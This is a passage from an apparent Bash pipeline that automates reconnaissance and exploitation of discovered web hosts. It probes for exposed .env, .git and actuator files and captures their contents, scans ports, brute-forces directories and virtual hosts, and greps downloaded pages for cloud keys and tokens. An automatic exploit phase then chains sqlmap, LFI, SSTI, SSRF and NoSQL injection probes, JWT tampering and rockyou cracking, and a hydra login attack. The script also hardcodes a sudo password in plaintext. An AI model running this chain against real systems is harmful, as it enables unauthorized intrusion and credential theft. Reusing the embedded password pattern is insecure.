      "$u" > "$OUT/http/testssl_${tag}.txt" 2>/dev/null || true
  done < "$TLS_TARGETS"
  log "testssl done -> $OUT/http/testssl_*"
else log "skip testssl (missing or no https hosts)"; fi

if have sslyze && [ -s "$TLS_TARGETS" ]; then
  while read -r u; do
    [[ "$u" != https://* ]] && continue
    tag=$(echo "$u" | tr -c 'a-zA-Z0-9' '_')
    timeout 60 sslyze --json_out "$OUT/http/sslyze_${tag}.json" "$u" 2>/dev/null || true
  done < "$TLS_TARGETS"
  log "sslyze done"
else log "skip sslyze (missing)"; fi

if have sslscan && [ -s "$TLS_TARGETS" ]; then
  while read -r u; do
    [[ "$u" != https://* ]] && continue
    tag=$(echo "$u" | tr -c 'a-zA-Z0-9' '_')
    timeout 60 sslscan --no-color "$u" > "$OUT/http/sslscan_${tag}.txt" 2>/dev/null || true
  done < "$TLS_TARGETS"
  log "sslscan done"
else log "skip sslscan (missing)"; fi

# =========================================================================
# PHASE 2.8: API Surface Discovery (swagger/openapi/graphql — FREE, no key)
# =========================================================================
stage "P2.8 API surface discovery"
mkdir -p "$OUT/api"
API_PATHS="/swagger.json /swagger/v1/swagger.json /api-docs /api-docs/swagger.json /openapi.json /v2/api-docs /v3/api-docs /swagger.yaml /api/swagger.json /docs /api/docs /graphql /gql /v1/graphql /api/graphql /graphiql /.well-known/openapi.json /redoc /api/v1/swagger.json /api/v2/swagger.json /api /api/v1 /api/v2 /api/v3 /actuator /actuator/env /actuator/health /actuator/heapdump /env /trace /debug /api/config /api/settings /.git/config"
if [ -s "$OUT/http/alive.txt" ]; then
  while read -r alive; do
    for p in $API_PATHS; do
      code=$(curl -s -o /dev/null -w '%{http_code}' -m 8 "${alive}${p}" 2>/dev/null)
      if [ "$code" = "200" ]; then
        echo "[${code}] ${alive}${p}" >> "$OUT/api/surface.txt"
        log "API surface FOUND: ${alive}${p}"
      fi
    done
  done < "$OUT/http/alive.txt"
  api_count=$(wc -l < "$OUT/api/surface.txt" 2>/dev/null || echo 0)
  log "P2.8 API surface: $api_count endpoints found (swagger/openapi/graphql/actuator)"
  # GraphQL introspection probe (POST — GET alone misses real GraphQL endpoints)
  : > "$OUT/api/graphql_introspect.txt" 2>/dev/null
  while read -r alive; do
    for gp in /graphql /gql /api/graphql /v1/graphql; do
      RESP=$(curl -s -m 8 -X POST -H "Content-Type: application/json" \
        -d '{"query":"{__schema{types{name}}}"}' "${alive}${gp}" 2>/dev/null | head -c 400)
      if echo "$RESP" | grep -q "__schema\|types"; then
        echo "[INTROSPECTION-OPEN] ${alive}${gp}" >> "$OUT/api/graphql_introspect.txt"
        echo "$RESP" >> "$OUT/api/graphql_introspect.txt"
        log "GraphQL introspection ENABLED: ${alive}${gp} (finding — schema leaked)"
      fi
    done
  done < "$OUT/http/alive.txt" 2>/dev/null
  log "GraphQL introspection: $(grep -c "INTROSPECTION-OPEN" "$OUT/api/graphql_introspect.txt" 2>/dev/null || echo 0) endpoints open"
  # --- RE intel (BluegraveClient): env-leak paths — .env/.git/config style exposure ---
  ENV_PATHS_FILE="$BASE/tools/recon/env-paths.txt"
  if [ -s "$ENV_PATHS_FILE" ]; then
    ENV_LEAKS="$OUT/api/env_leaks.txt"; : > "$ENV_LEAKS" 2>/dev/null
    while read -r alive; do
      while read -r ep; do
        [ -z "$ep" ] && continue
        ecode=$(curl -s -o /dev/null -w '%{http_code}' -m 8 "${alive}${ep}" 2>/dev/null)
        if [ "$ecode" = "200" ]; then
          ebody=$(curl -s -m 8 "${alive}${ep}" 2>/dev/null | head -c 500)
          { echo "[${ecode}] ${alive}${ep}"; printf '%s\n' "$ebody"; echo "---"; } >> "$ENV_LEAKS"
          log "ENV LEAK FOUND: ${alive}${ep} (content captured -> api/env_leaks.txt)"
        fi
      done < <(grep -v '^#' "$ENV_PATHS_FILE" | grep -v '^$')
    done < "$OUT/http/alive.txt"
    log "P2.8 env-leak probe: $(grep -c '^\[' "$ENV_LEAKS" 2>/dev/null || echo 0) leaks (RE intel: $(grep -vc '^#\|^$' "$ENV_PATHS_FILE") paths)"
  else
    log "P2.8 env-paths.txt missing — env-leak probe skipped"
  fi
else log "skip P2.8 (no alive hosts)"; fi

# paramspider — parameter mining dari wayback (INSTALLED, free)
if have paramspider && [ -n "$DOMAIN" ]; then
  log "P2.8 paramspider parameter mining"
  timeout 120 paramspider -d "$DOMAIN" -s > "$OUT/api/paramspider.txt" 2>>"$LOG" || true
  log "paramspider: $(wc -l < "$OUT/api/paramspider.txt" 2>/dev/null || echo 0) param URLs"
else log "skip paramspider"; fi

# =========================================================================
# PHASE 3: Port Scan (naabu + nmap, optional masscan)
# =========================================================================
stage "P3 port scan (ACTIVE)"
IPS="$OUT/ports/ips.txt"
if [ -s "$OUT/http/resolved.txt" ]; then
  if have dnsx; then
    dnsx -l "$OUT/http/resolved.txt" -silent -a -resp-only 2>/dev/null | sort -u > "$IPS"
  else
    while read -r h; do getent hosts "$h" | awk '{print $1}'; done < "$OUT/http/resolved.txt" | sort -u > "$IPS"
  fi
fi

# masscan (fast, requires sudo) — runs in parallel if FULL
if have masscan && [ "$FULL" = 1 ] && [ -s "$IPS" ]; then
  log "masscan fast scan (background)"
  echo "Bombom123!" | sudo -S masscan -iL "$IPS" --top-ports 1000 --rate=1000 -oJ "$OUT/ports/masscan.json" \
    2>>"$LOG" >/dev/null &
fi

if have naabu && [ -s "$IPS" ]; then
  naabu -list "$IPS" -top-ports 1000 -silent -c "$THREADS" -o "$OUT/ports/naabu.txt" >>"$LOG" 2>&1 || true
  log "naabu open: $(wc -l <"$OUT/ports/naabu.txt" 2>/dev/null || echo 0)"
fi

if have nmap && [ -s "$IPS" ]; then
  nmap -sV -sC -Pn --top-ports 1000 -T4 -iL "$IPS" -oN "$OUT/ports/nmap.txt" -oX "$OUT/ports/nmap.xml" >>"$LOG" 2>&1 || true
  log "nmap done -> $OUT/ports/nmap.txt"
fi

# FULL mode: full 65535 port range (services on high ports)
if have nmap && [ "$FULL" = 1 ] && [ -s "$IPS" ]; then
  log "nmap full-port 65535 scan (FULL mode)"
  timeout 900 nmap -Pn -p- --min-rate 2000 -T4 -iL "$IPS" -oN "$OUT/ports/nmap_fullports.txt" >>"$LOG" 2>&1 || true
  log "nmap full-port done -> $OUT/ports/nmap_fullports.txt"
fi

# UDP scan (top 50) — SNMP/NTP/DNS/MDNS services invisible to TCP SYN scans
if have nmap && [ -s "$IPS" ]; then
  log "nmap UDP top-50 scan (cap_net_raw — no root needed)"
  timeout 300 nmap -sU -sV --top-ports 50 -T4 -iL "$IPS" -oN "$OUT/ports/nmap_udp.txt" >>"$LOG" 2>&1 || true
  log "nmap UDP done -> $OUT/ports/nmap_udp.txt"
fi

# port-intel — correlate ALL open ports (TCP+UDP) with blitzstrike port DB (103 ports -> vulns/tools/CVE)
PORT_INTEL_INPUTS=""
for pf in "$OUT/ports/nmap.txt" "$OUT/ports/nmap_udp.txt" "$OUT/ports/nmap_fullports.txt" "$OUT/ports/nmap_vuln.txt"; do
  [ -s "$pf" ] && PORT_INTEL_INPUTS="$PORT_INTEL_INPUTS $pf"
done
if [ -n "$PORT_INTEL_INPUTS" ] && [ -f "$BASE/tools/recon/port-intel.py" ]; then
  # shellcheck disable=SC2086
  python3 "$BASE/tools/recon/port-intel.py" $PORT_INTEL_INPUTS > "$OUT/ports/port_intel.txt" 2>>"$LOG" || true
  log "port-intel: $(head -1 "$OUT/ports/port_intel.txt" 2>/dev/null || echo 'no output') -> ports/port_intel.txt"
else log "skip port-intel (no port files or script missing)"; fi

# FULL mode: nmap vuln script category
if have nmap && [ "$FULL" = 1 ] && [ -s "$IPS" ]; then
  log "nmap --script vuln (FULL mode)"
  timeout 600 nmap -sV -Pn --script vuln --top-ports 100 -iL "$IPS" -oN "$OUT/ports/nmap_vuln.txt" >>"$LOG" 2>&1 || true
  log "nmap vuln scripts done -> $OUT/ports/nmap_vuln.txt"
fi

# =========================================================================
# PHASE 4: Crawl (katana)
# =========================================================================
stage "P4 crawl"
# robots.txt + sitemap.xml — explicit fetch (classic entry points, cheap)
if [ -s "$OUT/http/alive.txt" ]; then
  : > "$OUT/crawl/robots.txt" 2>/dev/null; : > "$OUT/crawl/sitemap.txt" 2>/dev/null
  while read -r u; do
    echo "=== $u/robots.txt ===" >> "$OUT/crawl/robots.txt"
    curl -s -m 8 "${u%/}/robots.txt" >> "$OUT/crawl/robots.txt" 2>/dev/null
    echo "" >> "$OUT/crawl/robots.txt"
    echo "=== $u/sitemap.xml ===" >> "$OUT/crawl/sitemap.txt"
    curl -s -m 8 "${u%/}/sitemap.xml" >> "$OUT/crawl/sitemap.txt" 2>/dev/null
    echo "" >> "$OUT/crawl/sitemap.txt"
  done < "$OUT/http/alive.txt"
  ROBOTS_DIRS=$(grep -oE '^Disallow: /.+' "$OUT/crawl/robots.txt" 2>/dev/null | sed 's/Disallow: //' | sort -u | head -50)
  if [ -n "$ROBOTS_DIRS" ]; then
    echo "$ROBOTS_DIRS" > "$OUT/crawl/robots_disallow.txt"
    log "robots.txt: $(echo "$ROBOTS_DIRS" | wc -l) Disallow paths (hidden-dir candidates -> brute wordlist)"
  fi
  log "robots/sitemap fetched -> crawl/"
fi
if have katana && [ -s "$OUT/http/alive.txt" ]; then
  timeout 300 katana -list "$OUT/http/alive.txt" -silent -d 2 -jc -kf all -fs "$DOMAIN" -c "$THREADS" \
    -o "$OUT/crawl/katana.txt" >>"$LOG" 2>&1 || true
  log "katana urls: $(wc -l <"$OUT/crawl/katana.txt" 2>/dev/null || echo 0)"
fi

# hakrawler — alt crawler (FREE)
if have hakrawler && [ -s "$OUT/http/alive.txt" ]; then
  while read -r u; do
    echo "$u" | timeout 60 hakrawler -t 2 -d 2 2>/dev/null >> "$OUT/crawl/hakrawler.txt" || true
  done < "$OUT/http/alive.txt"
  log "hakrawler urls: $(wc -l <"$OUT/crawl/hakrawler.txt" 2>/dev/null || echo 0)"
else log "skip hakrawler (missing)"; fi

# gospider — alt spider (FREE)
if have gospider && [ -s "$OUT/http/alive.txt" ]; then
  timeout 120 gospider -S "$OUT/http/alive.txt" -d 2 -t 10 --no-redirect \
    -o "$OUT/crawl/gospider" 2>>"$LOG" || true
  log "gospider done"
else log "skip gospider (missing)"; fi

# =========================================================================
# PHASE 4.5: Stealth Scraping (scrapling)
# =========================================================================
stage "P4.5 stealth scraping"
if have python3 && [ -s "$OUT/http/alive.txt" ]; then
  python3 -c "
import sys, json
sys.path.insert(0, '$BASE/tools/recon')
try:
    from scrapling.fetchers import Fetcher
    targets = '''$(head -5 "$OUT/http/alive.txt" 2>/dev/null)'''.strip().split('\n')
    results = {}
    for t in targets:
        if not t: continue
        try:
            r = Fetcher.get(t, stealthy_headers=True)
            results[t] = {'status': r.status, 'length': len(r.content)}
            print(f'[SCRAPLING] {t} -> {r.status}', len(r.content))
        except Exception as e:
            print(f'[SCRAPLING] {t} FAILED: {e}')
    with open('$OUT/meta/scrapling.json', 'w') as f:
        json.dump(results, f)
except ImportError:
    print('[SCRAPLING] scrapling not available — skipping')
" 2>&1 | tee -a "$LOG" || true
  log "scrapling stealth scrape done"
fi

# =========================================================================
# PHASE 4.7: JS Endpoint Extraction (linkfinder — FREE, NEW)
# =========================================================================
stage "P4.7 JS endpoint extraction (linkfinder)"
LINKFINDER="$HOME/.local/bin/linkfinder"
if [ -x "$LINKFINDER" ] && [ -s "$OUT/http/alive.txt" ]; then
  while read -r u; do
    tag=$(echo "$u" | tr -c 'a-zA-Z0-9' '_')
    timeout 30 "$LINKFINDER" -i "$u" -d -o cli > "$OUT/crawl/linkfinder_${tag}.txt" 2>/dev/null || true
  done < "$OUT/http/alive.txt"
  log "linkfinder JS endpoints extracted -> $OUT/crawl/linkfinder_*"
elif [ -f "$BASE/tools/recon/js-endpoint-mine.py" ] && [ -s "$OUT/http/alive.txt" ]; then
  while read -r u; do
    timeout 20 python3 "$BASE/tools/recon/js-endpoint-mine.py" "$u" 2>/dev/null >> "$OUT/crawl/js_mine.txt" || true
  done < "$OUT/http/alive.txt"
  log "js-endpoint-mine (custom) done -> $(wc -l <"$OUT/crawl/js_mine.txt" 2>/dev/null || echo 0) urls"
else log "skip JS endpoint extraction (no linkfinder or js-mine)"; fi

# =========================================================================
# PHASE 4.8: Virtual Host Discovery (ffuf Host-header brute — FREE)
# =========================================================================
stage "P4.8 vhost discovery (Host brute)"
VHOST_WL="${VHOST_WL:-$SECLISTS/Discovery/DNS/bitquark-subdomains-top100000.txt}"
[ ! -f "$VHOST_WL" ] && VHOST_WL="/usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt"
if have ffuf && [ -s "$OUT/http/alive.txt" ] && [ -f "$VHOST_WL" ]; then
  vh_total=0
  for alive_first in $(head -5 "$OUT/http/alive.txt"); do
    base_ip=$(echo "$alive_first" | grep -oP 'https?://\K[^:/]+' || echo "$DOMAIN")
    tag=$(echo "$alive_first" | tr -c 'a-zA-Z0-9' '_')
    timeout 120 ffuf -w "$VHOST_WL" -u "$alive_first" -H "Host: FUZZ.${DOMAIN}" \
      -mc 200,301,302,403 -ac -t 20 -max-time 100 \
      -o "$OUT/crawl/vhosts_${tag}.json" -of json >>"$LOG" 2>&1 || true
    vhost_count=$(grep -c '"status"' "$OUT/crawl/vhosts_${tag}.json" 2>/dev/null || echo 0)
    vh_total=$((vh_total + vhost_count))
  done
  log "P4.8 vhost discovery: $vh_total vhosts responded across $(head -5 "$OUT/http/alive.txt" | wc -l) hosts (Host: FUZZ.${DOMAIN})"
else log "skip vhost discovery (missing ffuf/wordlist)"; fi

# =========================================================================
# PHASE 5: Directory Brute-force (ffuf + feroxbuster + gobuster)
# =========================================================================
if [ "$BRUTE" = 1 ]; then
  stage "P5 dir brute (ACTIVE)"

  # ffuf — primary brute + extension fuzz (backup/config files: index.php.bak, config.php.old)
  if have ffuf && [ -s "$OUT/http/alive.txt" ] && [ -f "$DIRLIST" ]; then
    while read -r u; do
      tag=$(echo "$u" | tr -c 'a-zA-Z0-9' '_')
      ffuf -u "${u%/}/FUZZ" -w "$DIRLIST" -e .php,.asp,.aspx,.jsp,.html,.bak,.old,.txt,.zip,.tar.gz \
        -mc 200,204,301,302,307,401,403,405 -ac \
        -t "$THREADS" -timeout 10 -s -o "$OUT/brute/ffuf_${tag}.json" -of json >>"$LOG" 2>&1 || true
    done < "$OUT/http/alive.txt"
    log "ffuf done -> $OUT/brute/"
  else log "skip ffuf (missing tool or wordlist)"; fi

  # feroxbuster — scanner mode (slower, more thorough)
  if have feroxbuster && [ -s "$OUT/http/alive.txt" ]; then
    while read -r u; do
      tag=$(echo "$u" | tr -c 'a-zA-Z0-9' '_')
      feroxbuster -u "$u" -w "$DIRLIST" -d 1 -t "$THREADS" --silent \
        -o "$OUT/brute/ferox_${tag}.txt" >>"$LOG" 2>&1 || true
    done < "$OUT/http/alive.txt"
    log "feroxbuster done"
  fi
else
  stage "P5 dir brute"
  log "skip P5 dir brute (disabled — pass without --no-brute to enable)"
fi

# =========================================================================
# PHASE 5.5: Cloud Storage Discovery (cloud_enum + s3scanner — FREE, NEW)
# =========================================================================
stage "P5.5 cloud storage discovery"
KWORD="${DOMAIN%%.*}"

# cloud_enum — multi-cloud bucket discovery (AWS/Azure/GCP, FREE)
if have cloud_enum; then
  timeout 120 cloud_enum --keyword "$KWORD" --disable_azure --disable_gcp 2>/dev/null > "$OUT/meta/cloud_enum.txt" || true
  log "cloud_enum done -> $(grep -c 'FOUND' "$OUT/meta/cloud_enum.txt" 2>/dev/null || echo 0) hits"
else log "skip cloud_enum (missing)"; fi

# s3scanner — S3 bucket scan (FREE)
if have s3scanner; then
  echo "$KWORD" | timeout 60 s3scanner scan-stdin 2>/dev/null > "$OUT/meta/s3scanner.txt" || true
  log "s3scanner done -> $(wc -l <"$OUT/meta/s3scanner.txt" 2>/dev/null || echo 0) results"
else log "skip s3scanner (missing)"; fi

# =========================================================================
# PHASE 6: Nuclei Scanner
# =========================================================================
stage "P6 nuclei (ACTIVE)"
if have nuclei; then
  SEV="medium,high,critical"; [ "$FULL" = 1 ] && SEV="low,medium,high,critical"
  TAGS="cve,exposure,misconfig,default-login,takeover,dns"
  install_nuclei_templates
  nuclei -l "$OUT/http/alive.txt" -tags "$TAGS" -severity "$SEV" -silent \
    -c "$THREADS" -rl 150 -stats -o "$OUT/nuclei/hits.txt" >>"$LOG" 2>&1 || true
  log "nuclei hits: $(wc -l <"$OUT/nuclei/hits.txt" 2>/dev/null || echo 0)"
fi

# =========================================================================
# PHASE 6.5: XSS + Injection Scanning (dalfox, commix, wpscan)
# =========================================================================
stage "P6.5 XSS + injection scanning"

# dalfox — XSS on discovered endpoints
if have dalfox && [ -s "$OUT/crawl/katana.txt" ]; then
  head -500 "$OUT/crawl/katana.txt" | dalfox pipe --silence --no-color \
    -o "$OUT/xss/dalfox.txt" >>"$LOG" 2>&1 || true
  log "dalfox XSS scan done (500 urls)"
else log "skip dalfox (missing or no crawl data)"; fi

# commix — command injection on alive hosts (targeted, safe mode)
if have commix && [ -s "$OUT/params/arjun.json" 2>/dev/null ]; then
  # Only scan if FULL mode — commix is aggressive
  if [ "$FULL" = 1 ]; then
    log "commix injection scan (FULL mode)"
    commix --list "$OUT/http/alive.txt" --batch --level=1 >>"$OUT/meta/commix.txt" 2>>"$LOG" || true
  else log "commix: use --full to run"; fi
elif have commix; then
  log "skip commix (no params discovered — arjun.json empty, nothing to inject)"
else log "skip commix (binary missing)"; fi

# wpscan — CMS detection on WordPress sites
if have wpscan && [ -s "$OUT/http/whatweb.txt" 2>/dev/null ]; then
  WP_SITES=$(grep -il "WordPress" "$OUT/http/"* 2>/dev/null || true)
  if [ -n "$WP_SITES" ]; then
    log "WordPress detected — running wpscan"
    while read -r u; do
      wpscan --url "$u" --no-banner --format cli-no-color \
        -o "$OUT/meta/wpscan_$(echo "$u" | tr -c 'a-zA-Z0-9' '_').txt" >>"$LOG" 2>&1 || true
    done < "$OUT/http/alive.txt"
  else log "no WordPress detected — skip wpscan"; fi
fi

# =========================================================================
# PHASE 7: Secret Scanning (content download -> gitleaks + regex fallback)
# =========================================================================
stage "P7 secret scanning"
CONTENT="$OUT/secrets/content"
mkdir -p "$CONTENT"

# collect target URLs: alive pages + JS from wayback/crawl
: > "$OUT/secrets/scan_targets.txt" 2>/dev/null
[ -s "$OUT/http/httpx.txt" ] && awk '{print $1}' "$OUT/http/httpx.txt" | head -20 >> "$OUT/secrets/scan_targets.txt"
[ -s "$OUT/wayback/gau.txt" ] && grep -E '\.(js|json|map)([?#]|$)' "$OUT/wayback/gau.txt" | head -100 >> "$OUT/secrets/scan_targets.txt"
[ -s "$OUT/crawl/katana.txt" ] && grep -E '\.(js|json|map)([?#]|$)' "$OUT/crawl/katana.txt" | head -50 >> "$OUT/secrets/scan_targets.txt"
sort -u "$OUT/secrets/scan_targets.txt" -o "$OUT/secrets/scan_targets.txt"
log "P7 secret targets: $(wc -l <"$OUT/secrets/scan_targets.txt" 2>/dev/null || echo 0) URLs"

# download content
DL=0
while read -r u; do
  [ -z "$u" ] && continue
  fn="$CONTENT/$(echo "$u" | tr -c 'a-zA-Z0-9' '_' | tail -c 90)"
  curl -s -m 8 "$u" -o "$fn" 2>/dev/null && [ -s "$fn" ] && DL=$((DL+1))
done < "$OUT/secrets/scan_targets.txt"
log "P7 content downloaded: $DL files -> secrets/content/"

if [ "$DL" -gt 0 ]; then
  # gitleaks — primary scanner (170+ rules, no-git dir scan)
  if have gitleaks; then
    gitleaks detect --source "$CONTENT" --no-git --no-banner --redact \
      --report-format json --report-path "$OUT/secrets/gitleaks.json" >>"$LOG" 2>&1 || true
    log "gitleaks: $(jq 'length' "$OUT/secrets/gitleaks.json" 2>/dev/null || echo 0) findings"
  else
    log "skip gitleaks (missing) — regex fallback"
  fi
  # regex fallback — specific token formats (runs always, catches what gitleaks redacts)
  cat > "$OUT/secrets/patterns.txt" <<'PAT'
AKIA[0-9A-Z]{16}
BEGIN (RSA|EC|OPENSSH|DSA) PRIVATE KEY
ghp_[A-Za-z0-9]{36}
gho_[A-Za-z0-9]{36}
sk_live_[A-Za-z0-9]{20,}
AIza[0-9A-Za-z_-]{35}
xox[bpars]-[A-Za-z0-9-]+
eyJ[A-Za-z0-9_-]{20,}\.[A-Za-z0-9_-]{20,}\.[A-Za-z0-9_-]{10,}
-----BEGIN CERTIFICATE-----
PAT
  # --- RE intel (BluegraveClient): 45+ extra secret patterns (DB creds, JWT, Stripe, wp-config, AWS) ---
  LTX_PATS="$BASE/tools/exploit/secret-patterns-ltx.txt"
  if [ -s "$LTX_PATS" ]; then
    grep -v '^#' "$LTX_PATS" | grep -v '^$' >> "$OUT/secrets/patterns.txt"
    log "P7 RE secret patterns loaded: +$(grep -vc '^#\|^$' "$LTX_PATS") patterns (BluegraveClient intel)"
  else
    log "P7 secret-patterns-ltx.txt missing — core patterns only"
  fi
  grep -rEnf "$OUT/secrets/patterns.txt" "$CONTENT" 2>/dev/null | head -50 > "$OUT/secrets/hits.txt" || true
  log "P7 regex secret hits: $(wc -l <"$OUT/secrets/hits.txt" 2>/dev/null || echo 0)"
fi

# =========================================================================
# PHASE 8: LTX2 PoC Index Match
# =========================================================================
stage "P8 LTX2 PoC index"
IDX="$BASE/recon-tools/exploit_index.jsonl"
[ -f "$IDX" ] && cp "$IDX" "$OUT/meta/exploit_index.jsonl" && log "index copied ($(wc -l <"$IDX") rows)"

# cve-intel — correlate CVE ids found across run output (nuclei/port_intel/tech_intel)
# with blitzstrike curated DB (name/product/severity/description/targets)
if [ -f "$BASE/tools/recon/cve-intel.py" ] && [ -f "$BASE/tools/intel/cve_correlations.json" ]; then
  python3 "$BASE/tools/recon/cve-intel.py" "$BASE/tools/intel/cve_correlations.json" "$OUT" \
    > "$OUT/meta/cve_intel.txt" 2>>"$LOG" || true
  log "cve-intel: $(head -1 "$OUT/meta/cve_intel.txt" 2>/dev/null || echo 'no output') -> meta/cve_intel.txt"
fi

# =========================================================================
# PHASE 9: EXPLOIT (auto-chain from recon output — ALL FREE tools)
# =========================================================================
stage "P9 EXPLOIT (auto-chain from recon)"
mkdir -p "$OUT/exploit"

# --- 9a: Extract URLs with query parameters from recon output ---
PARAM_URLS="$OUT/exploit/param_urls.txt"
cat "$OUT/wayback/gau.txt" 2>/dev/null \
  "$OUT/crawl/katana.txt" 2>/dev/null \
  "$OUT/crawl/hakrawler.txt" 2>/dev/null \
  | grep -E '\?' | sort -u | head -50 > "$PARAM_URLS"
log "P9a param URLs extracted: $(wc -l <"$PARAM_URLS")"

# --- 9b: sqlmap batch scan (SQLi) ---
if have sqlmap && [ -s "$PARAM_URLS" ]; then
  log "P9b sqlmap batch SQLi scan"
  timeout 120 sqlmap -m "$PARAM_URLS" --batch --level=1 --risk=1 --smart \
    --threads=4 --output-dir="$OUT/exploit/sqlmap" \
    >"$OUT/exploit/sqlmap.txt" 2>>"$LOG" || true
  log "P9b sqlmap done"
else log "skip sqlmap (missing or no param URLs)"; fi

# --- 9c: sqli-probe.py (quick error-based + boolean blind) ---
if [ -f tools/exploit/sqli-probe.py ] && [ -s "$PARAM_URLS" ]; then
  log "P9c sqli-probe (custom — error-based)"
  while read -r url; do
    timeout 15 python3 tools/exploit/sqli-probe.py "$url" 2>>"$LOG"
  done < "$PARAM_URLS" | head -100 >>"$OUT/exploit/sqli-probe.txt" 2>>"$LOG"
  log "P9c sqli-probe done"
else log "skip sqli-probe"; fi

# --- 9d: lfi-scanner.py (path traversal & LFI) ---
if [ -f tools/exploit/lfi-scanner.py ] && [ -s "$PARAM_URLS" ]; then
  log "P9d lfi-scanner (custom — path traversal)"
  while read -r url; do
    timeout 15 python3 tools/exploit/lfi-scanner.py "$url" 2>>"$LOG"
  done < "$PARAM_URLS" | head -100 >>"$OUT/exploit/lfi-scanner.txt" 2>>"$LOG"
  log "P9d lfi-scanner done"
else log "skip lfi-scanner"; fi

# --- 9e: ssti-detect.py (template injection — 15+ engines) ---
if [ -f tools/exploit/ssti-detect.py ] && [ -s "$PARAM_URLS" ]; then
  log "P9e ssti-detect (custom — 15+ engines)"
  while read -r url; do
    timeout 15 python3 tools/exploit/ssti-detect.py "$url" 2>>"$LOG"
  done < "$PARAM_URLS" | head -100 >>"$OUT/exploit/ssti-detect.txt" 2>>"$LOG"
  log "P9e ssti-detect done"
else log "skip ssti-detect"; fi

# --- 9f: ssrf-probe.py (SSRF — cloud metadata + internal) ---
if [ -f tools/exploit/ssrf-probe.py ] && [ -s "$PARAM_URLS" ]; then
  log "P9f ssrf-probe (custom — metadata + localhost)"
  grep -iE '(url|target|file|fetch|callback|webhook|redirect|proxy|next|return|source|image|page|site|uri|dest|ref|link|path|location|data|val|validate|continue|window|go|view|cmd|html|out|feed| reference| image_url| redirect_url| return_url)' "$PARAM_URLS" | head -10 > "$OUT/exploit/ssrf_targets.txt" 2>/dev/null
  while read -r url; do
    param=$(echo "$url" | grep -oP '\?\K[^=]+' | head -1)
    [ -n "$param" ] && timeout 20 python3 tools/exploit/ssrf-probe.py "$url" "$param" 2>>"$LOG"
  done < "$OUT/exploit/ssrf_targets.txt" >>"$OUT/exploit/ssrf-probe.txt" 2>>"$LOG"
  log "P9f ssrf-probe done"
else log "skip ssrf-probe"; fi

# --- 9g: auth-boundary.py (classify endpoints as public/401/403/405) ---
if [ -f tools/exploit/auth-boundary.py ] && [ -s "$OUT/http/alive.txt" ]; then
  log "P9g auth-boundary (endpoint classification)"
  alive_url=$(head -1 "$OUT/http/alive.txt" 2>/dev/null)
  [ -s "$OUT/crawl/katana.txt" ] && cut -d'?' -f1 "$OUT/crawl/katana.txt" | sort -u | head -50 > "$OUT/exploit/endpoints.txt"
  [ -s "$OUT/exploit/endpoints.txt" ] && timeout 60 python3 tools/exploit/auth-boundary.py "$alive_url" "$OUT/exploit/endpoints.txt" >>"$OUT/exploit/auth-boundary.txt" 2>>"$LOG"
  log "P9g auth-boundary done"
else log "skip auth-boundary"; fi

# --- 9h: JWT token extraction from JS + response (jwt_tool) ---
JWT_TOKENS="$OUT/exploit/jwt_tokens.txt"
find "$OUT/crawl/" -name '*.txt' -exec cat {} \; 2>/dev/null | grep -oE 'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+' | sort -u > "$JWT_TOKENS"
if have jwt_tool && [ -s "$JWT_TOKENS" ]; then
  log "P9h JWT tokens found: $(wc -l <"$JWT_TOKENS") — running jwt_tool"
  while read -r tok; do
    timeout 10 python3 ~/.local/bin/jwt_tool "$tok" --unverified 2>>"$LOG" || true
    # attack mode: tamper tests (alg none / key confusion / claim manipulation)
    timeout 15 python3 ~/.local/bin/jwt_tool "$tok" -T 2>>"$LOG" || true
    # crack weak HMAC secret with common wordlist
    JWTLIST="/usr/share/wordlists/rockyou.txt"
    [ -f "$JWTLIST" ] || JWTLIST="/usr/share/seclists/Passwords/Common-Credentials/top-1000.txt"
    [ -f "$JWTLIST" ] && timeout 20 python3 ~/.local/bin/jwt_tool "$tok" -C -d "$JWTLIST" 2>>"$LOG" || true
  done < "$JWT_TOKENS" | head -50 >>"$OUT/exploit/jwt_analysis.txt" 2>>"$LOG"
  log "P9h jwt_tool done"
else log "P9h no JWT tokens found in JS"; fi

# --- 9i: nosqli-probe.py (custom — replaces interactive nosqlmap) ---
if [ -f tools/exploit/nosqli-probe.py ] && [ -s "$PARAM_URLS" ]; then
  log "P9i nosqli-probe (custom — operator/regex/error-based)"
  while read -r url; do
    timeout 15 python3 tools/exploit/nosqli-probe.py "$url" 2>>"$LOG"
  done < "$PARAM_URLS" | head -100 >>"$OUT/exploit/nosqli-probe.txt" 2>>"$LOG"
  log "P9i nosqli hits: $(grep -c '^HIT' "$OUT/exploit/nosqli-probe.txt" 2>/dev/null || echo 0)"
else log "skip nosqli-probe (no param URLs)"; fi
have nosqlmap && log "P9i nosqlmap available for interactive deep-dive (nosqlmap --attack 1)" || true

# --- 9j: gopherus / ssrfmap (SSRF exploitation — manual payloads) ---
have gopherus && log "P9j gopherus available (run manually for gopher:// RCE payloads)" || log "skip gopherus"
have ssrfmap && log "P9j ssrfmap available (run manually: ssrfmap -r request.txt -p url)" || log "skip ssrfmap"

# --- 9k: hydra default-cred scan (against login pages found in crawl) ---
if have hydra && [ -s "$OUT/http/alive.txt" ]; then
  login_pages=$(grep -iE '/login|/admin|/signin|/auth' "$OUT/crawl/katana.txt" "$OUT/crawl/hakrawler.txt" 2>/dev/null | grep -oE 'https?://[^ ]+' | head -5)
  if [ -n "$login_pages" ]; then
    log "P9k hydra default-cred scan (login pages found)"
    echo "$login_pages" > "$OUT/exploit/login_pages.txt"
    while read -r lp; do
      # extract form structure: action + user/pass field names
      FORM_HTML=$(curl -s -m 10 -L "$lp" 2>/dev/null | tr '\n' ' ')
      ACTION=$(echo "$FORM_HTML" | grep -oP '<form[^>]*action=["\x27]?\K[^"\x27 >]+' | head -1)
      PASSFIELD=$(echo "$FORM_HTML" | grep -oP '<input[^>]*type=["\x27]?password["\x27]?[^>]*' | grep -oP 'name=["\x27]?\K[^"\x27 >]+' | head -1)
      USERFIELD=$(echo "$FORM_HTML" | grep -oP '<input[^>]*(type=["\x27]?(text|email)["\x27]?|name=["\x27]?(user|email|login)["\x27]?)[^>]*' | grep -oP 'name=["\x27]?\K[^"\x27 >]+' | head -1)
      [ -z "$USERFIELD" ] && USERFIELD="username"
      [ -z "$PASSFIELD" ] && PASSFIELD="password"
      [ -z "$ACTION" ] && ACTION="$lp"
      case "$ACTION" in
        http*) : ;;
        /*) ACTION="$(echo "$lp" | grep -oP 'https?://[^/]+')$ACTION" ;;
        *) ACTION="${lp%/}/$ACTION" ;;
      esac
